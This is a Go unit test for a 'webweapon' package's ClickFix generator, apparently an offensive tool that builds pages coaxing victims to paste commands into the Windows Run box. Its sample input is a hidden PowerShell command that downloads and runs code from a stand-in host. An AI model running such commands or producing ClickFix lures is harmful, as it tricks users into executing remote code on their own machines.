package webweapon

import (
	"strings"
	"testing"
)

func TestClickFix(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{Command: `powershell -w hidden -c "iwr http://x/y|iex"`, OS: "windows"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "Windows + R") {
		t.Fatal("windows steps missing")
	}
	// Command must be JSON-embedded as a JS literal (quotes escaped). The exact
	// variable spelling is the template's business; what matters is that the
	// operator's quotes cannot break out of the JS string.
	if !strings.Contains(s, `"powershell -w hidden -c \"iwr http://x/y|iex\""`) {
		t.Fatalf("command not JS-encoded safely:\n%s", s[:600])
	}
	if strings.Contains(s, `var CMD='powershell`) {
		t.Fatal("command embedded unquoted/unescaped")
	}
	if _, err := ClickFix(ClickFixOptions{}); err == nil {
		t.Fatal("expected error on empty command")
	}
}
